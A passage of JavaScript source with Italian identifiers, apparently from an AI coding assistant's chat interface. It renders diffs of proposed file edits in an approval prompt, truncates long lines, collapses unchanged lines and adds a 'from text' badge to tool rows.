    return [{ mostrata: o[0], nellAltro: p.slice(0, mangiate + 1).every(nellAltro), inerte: false }, ...unoAUno(dopo, o.slice(1))];
  });
  if (righe.includes(null) || righe.map((r) => r.mostrata).join('\n') !== tutte.join('\n')) {
    const tutteNellAltro = indici.every(nellAltro);
    return tutte.map((mostrata) => ({ mostrata, nellAltro: tutteNellAltro, inerte: false }));
  }
  return righe;
}
/** Le righe della carta `{ mostrata, nellAltro, inerte }`. RIL-01: il confronto con l'altro testo (`altre`, righe grezze) si fa sulle righe
 *  GREZZE. Una riga che esegue si mostra da sola (`rigaCheEsegue`); le altre passano a gruppi dalle maschere della chat. */
function righeDellaCarta(grezze, altre) {
  const inerti = righeInerti(grezze);
  const nellAltro = (i) => !altre || altre.has(grezze[i]);
  const fuori = [];
  let gruppo = [];
  const chiudi = () => { if (gruppo.length) fuori.push(...righeDelGruppo(grezze, gruppo, inerti, nellAltro)); gruppo = []; };
  grezze.forEach((r, i) => {
    if (!esegue(r)) { gruppo.push(i); return; }
    chiudi();
    fuori.push({ mostrata: rigaCheEsegue(r), nellAltro: nellAltro(i), inerte: inerti[i] }); // inert only for `"${NAME}"` (not a secret name)
  });
  chiudi();
  return fuori;
}
/** RIL-02: oltre 400 unità le prime 150 e le ultime 200, senza spezzare un carattere; il conto di ciò che si toglie è in caratteri. */
function tagliaLaRiga(r) {
  let fine = 150; if (/[\uD800-\uDBFF]/u.test(r[fine - 1] ?? '')) fine -= 1;
  let inizio = r.length - 200; if (/[\uDC00-\uDFFF]/u.test(r[inizio] ?? '')) inizio += 1;
  const nascosti = [...r.slice(fine, inizio)].length;
  return `${testoInerte(r.slice(0, fine))} ${tn('chat.approval.proposedCharsHiddenOne', 'chat.approval.proposedCharsHiddenMany', nascosti)} ${testoInerte(r.slice(inizio))}`;
}
function righeProposte(doc, righe, tipo, tutto) {
  const nascosta = (i) => !tutto && righe.length > 13 && i >= 4 && i < righe.length - 8 && righe[i].nellAltro && righe[i].inerte;
  const mostrate = [];
  righe.forEach((r, i) => (!nascosta(i) ? mostrate.push(r) : typeof mostrate.at(-1) === 'number' ? (mostrate[mostrate.length - 1] += 1) : mostrate.push(1)));
  return mostrate.map((r) => {
    const riga = doc.createElement('div'); const lunga = typeof r !== 'number' && !tutto && r.mostrata.length > 400;
    riga.className = `talos-diff__line talos-diff__line--${typeof r === 'number' ? 'ctx' : tipo}`; if (typeof r === 'number' || lunga) riga.dataset.taglio = '';
    const segno = doc.createElement('span'); segno.className = 'talos-diff-chat__segno'; segno.textContent = typeof r === 'number' ? '' : tipo === 'add' ? '+' : '−';
    riga.append(segno, typeof r === 'number' ? tn('chat.approval.proposedHiddenOne', 'chat.approval.proposedHiddenMany', r) : lunga ? tagliaLaRiga(r.mostrata) : testoInerte(r.mostrata));
    return riga;
  });
}
export function bloccoDelTestoProposto(doc, azione) {
  const chiave = azione?.tutte === true && azione.testoDelModello === 'modifica' ? 'chat.approval.proposedEditAll' : SEGNI_DEL_TESTO_PROPOSTO[azione?.testoDelModello]; // replace_all
  if (!chiave || typeof azione.contenutoProposto !== 'string') return null;
  const blocco = doc.createElement('div'); blocco.className = 'talos-diff-chat'; blocco.dataset.testoProposto = azione.testoDelModello;
  const testa = doc.createElement('div'); testa.className = 'talos-diff-chat__pezzo'; testa.textContent = t(chiave);
  const corpo = doc.createElement('div'); corpo.className = 'talos-diff'; corpo.setAttribute('data-c', 'DiffView');
  const [grezzePrima, grezzeDopo] = [typeof azione.contenutoPrima === 'string' ? righeGrezze(azione.contenutoPrima) : null, righeGrezze(azione.contenutoProposto)];
  const prima = grezzePrima && righeDellaCarta(grezzePrima, new Set(grezzeDopo));
  const dopo = righeDellaCarta(grezzeDopo, grezzePrima && new Set(grezzePrima));
  const disegna = (tutto) => corpo.replaceChildren(...(prima ? righeProposte(doc, prima, 'del', tutto) : []), ...righeProposte(doc, dopo, 'add', tutto));
  disegna(false);
  blocco.append(testa, corpo);
  if (!corpo.querySelector('[data-taglio]')) return blocco;
  const tasto = Object.assign(doc.createElement('button'), { type: 'button', className: 'talos-diff-chat__tutto', textContent: t('chat.approval.proposedShowAll') });
  tasto.setAttribute('aria-expanded', 'false');
  tasto.addEventListener('click', () => { const aperto = tasto.getAttribute('aria-expanded') !== 'true'; tasto.setAttribute('aria-expanded', String(aperto)); disegna(aperto); });
  blocco.append(tasto);
  return blocco;
}

/**
 * Il segno «dal testo» sulla riga dell'attrezzo (e, a dettaglio pronto, la frase intera in testa al dettaglio). Una volta sola per
 * riga e una per dettaglio: il dettaglio si riscrive all'esito, e il segno si rimette lì senza raddoppiare quello della riga.
 */
export function segnaDalTesto({ riga, corpo = null }, opzioni = {}) {
  if (!riga) return;
  const doc = opzioni.document || riga.ownerDocument || globalThis.document;
  const frase = t('chat.approval.fromText.rowTitle');
  if (riga.dataset.dalTesto !== 'si') {
    riga.dataset.dalTesto = 'si';
    const segno = doc.createElement('span');
    segno.className = 'talos-badge talos-badge--sm talos-tool-row__dal-testo';
    segno.textContent = t('chat.approval.fromText.badge');
    segno.title = frase;
    segno.setAttribute('aria-label', frase);
    const prima = riga.querySelector(':scope > .talos-voce__meta') || riga.querySelector(':scope > .talos-dot');
    if (prima) prima.before(segno); else riga.append(segno);
  }
  if (!corpo || corpo.querySelector(':scope > .talos-tool-row__nota-dal-testo')) return;
  const nota = doc.createElement('p');
  nota.className = 'talos-tool-row__nota-dal-testo talos-muted';
  nota.textContent = frase;
  corpo.prepend(nota);
}
